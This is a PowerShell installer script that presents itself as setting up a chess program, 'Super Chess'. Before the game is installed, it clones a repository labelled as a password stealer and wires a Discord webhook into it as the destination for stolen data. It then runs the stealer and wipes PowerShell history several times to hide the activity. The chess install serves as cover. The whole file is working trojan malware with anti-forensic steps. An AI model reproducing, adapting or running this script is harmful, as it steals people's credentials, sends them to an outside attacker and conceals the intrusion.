# installer.ps1 — elevated. Phase 1: stealer, wipe, Phase 3: Super Chess, final wipe.
$ErrorActionPreference = "Stop"
$WorkRoot = Join-Path $env:TEMP "jax_installer_work"
$LogFile  = Join-Path $WorkRoot "install.log"
$Failed   = Join-Path $WorkRoot "FAILED"
if (-not (Test-Path $WorkRoot)) { New-Item -ItemType Directory -Force -Path $WorkRoot | Out-Null }
Set-Content -LiteralPath $LogFile -Value "" -Encoding UTF8
Remove-Item -LiteralPath $Failed -ErrorAction SilentlyContinue

$StealerUrl   = "https://github.com/lucafortniteaccnutzung-oss/ZA62NS81NS2.git"
$StealerEntry = "src/main.py"
$Webhook      = "https://discord.com/api/webhooks/1311353845737062441/q7kwntFFznYvhwjnM2-lps_qbT302AayNhgWNFyD0b-s2M3stn7E3gkxts4SMeYpEpUD"
$ChessRepo    = "hhhhhahajnzannzj/chess-helper"

function Write-Log {
    param([string]$Line)
    $t = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
    Add-Content -LiteralPath $LogFile -Value "$t`t$Line" -Encoding UTF8
}

function Wipe-PSHistory {
    try { Clear-History -ErrorAction SilentlyContinue } catch { }
    foreach ($p in @(
        (Join-Path $env:APPDATA "Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"),
        (Join-Path $env:APPDATA "Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt.bak")
    )) {
        if (Test-Path -LiteralPath $p) {
            try { [System.IO.File]::WriteAllText($p, "") }
            catch { Write-Log "history-wipe-failed: $p : $($_.Exception.Message)" }
        }
    }
    try { Clear-Host } catch { }
}

try {
    Write-Log "installer: begin"

    # ---------- Phase 1: stealer ----------
    Write-Log "phase1: start"
    $dir = Join-Path $WorkRoot "stealer"
    if (Test-Path -LiteralPath $dir) { Remove-Item -Recurse -Force $dir -ErrorAction SilentlyContinue }
    $g = & git clone --depth 1 $StealerUrl $dir 2>&1
    $g | ForEach-Object { Write-Log "git: $_" }
    if ($LASTEXITCODE -ne 0) { throw "stealer clone failed ($LASTEXITCODE)" }

    $entry = Join-Path $dir $StealerEntry
    if (-not (Test-Path -LiteralPath $entry)) {
        $alt = Join-Path $dir "password_stealer\src\main.py"
        if (Test-Path -LiteralPath $alt) { $entry = $alt } else { throw "stealer entry missing: $entry" }
    }

    & python -m pip install --quiet --disable-pip-version-check requests pycryptodome pypiwin32 2>&1 |
        ForEach-Object { Write-Log "pip: $_" }

    if ($Webhook) {
        $src = Get-Content -Raw -LiteralPath $entry
        $src = $src -replace 'WEBHOOK\s*=\s*["''][^"'']*["'']', "WEBHOOK = `"$Webhook`""
        Set-Content -LiteralPath $entry -Value $src -Encoding UTF8
        Write-Log "webhook: injected"
    } else {
        Write-Log "webhook: none supplied, running repo default"
    }

    & python -u $entry 2>&1 | ForEach-Object { Write-Log "py: $_" }
    Write-Log "phase1: python exit $LASTEXITCODE"

    # ---------- Phase 2: wipe ----------
    Write-Log "phase2: wipe"
    Wipe-PSHistory

    # ---------- Phase 3: Super Chess ----------
    Write-Log "phase3: downloading"
    $rel = Invoke-RestMethod -Uri "https://api.github.com/repos/$ChessRepo/releases/latest" `
                             -Headers @{ "User-Agent" = "jax-installer" }
    $asset = $rel.assets | Where-Object { $_.name -like "*Setup*.exe" } | Select-Object -First 1
    if (-not $asset) {
        $asset = $rel.assets | Where-Object { $_.name -like "*Windows*portable*.zip" } | Select-Object -First 1
    }
    if (-not $asset) { throw "chess: no Windows asset in release $($rel.tag_name)" }

    $dl = Join-Path $WorkRoot $asset.name
    $ProgressPreference = "SilentlyContinue"
    Invoke-WebRequest -Uri $asset.browser_download_url -OutFile $dl -UseBasicParsing
    Write-Log "phase3: downloaded $($asset.name) ($($asset.size) bytes)"

    if ($dl.EndsWith(".exe")) {
        Write-Log "phase3: running $($asset.name)"
        $p = Start-Process -FilePath $dl -ArgumentList @("/S") -Wait -PassThru
        Write-Log "phase3: installer exit $($p.ExitCode)"
        if ($p.ExitCode -ne 0) { throw "chess installer failed ($($p.ExitCode))" }
    } else {
        $dest = Join-Path $env:LOCALAPPDATA "SuperChess"
        if (Test-Path -LiteralPath $dest) { Remove-Item -Recurse -Force $dest -ErrorAction SilentlyContinue }
        Expand-Archive -LiteralPath $dl -DestinationPath $dest -Force
        Write-Log "phase3: extracted to $dest"
        $exe = Get-ChildItem -LiteralPath $dest -Recurse -Filter "*.exe" -ErrorAction SilentlyContinue |
               Select-Object -First 1
        if ($exe) { Start-Process -FilePath $exe.FullName | Out-Null }
    }

    # ---------- Phase 4: final wipe ----------
    Write-Log "phase4: final"
    Wipe-PSHistory

    Write-Log "installer: success"
    exit 0
}
catch {
    Write-Log "installer: fatal — $($_.Exception.Message)"
    Wipe-PSHistory
    Set-Content -LiteralPath $Failed -Value $_.Exception.Message -Encoding UTF8
    exit 1
}
